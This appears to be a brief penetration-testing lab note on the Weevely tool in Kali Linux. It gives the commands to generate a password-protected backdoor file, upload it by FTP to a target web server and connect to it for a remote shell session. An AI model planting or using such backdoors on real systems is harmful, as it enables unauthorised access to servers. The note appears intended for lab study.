Weevely is a tool on kali linux to generate files that can be used to create reverse shells.

# Usage:


### Create a backdoor 

```weevely generate PASSWORD /home/champuser/mybackdoor```

*generates a file called mybackdoor with the password "PASSWORD"*

___

### Use the backdoor 

```weevely http://10.0.5.25/upload/mybackdoor PASSWORD```

*creates a reverse shell session, make sure you upload the file to the attack target using ftp*

___
### Use weevely

```:audit filesystem```

*allows you to audit the filesystem, if commands like id, whoami, etc. arent working, typing this fixed that issue*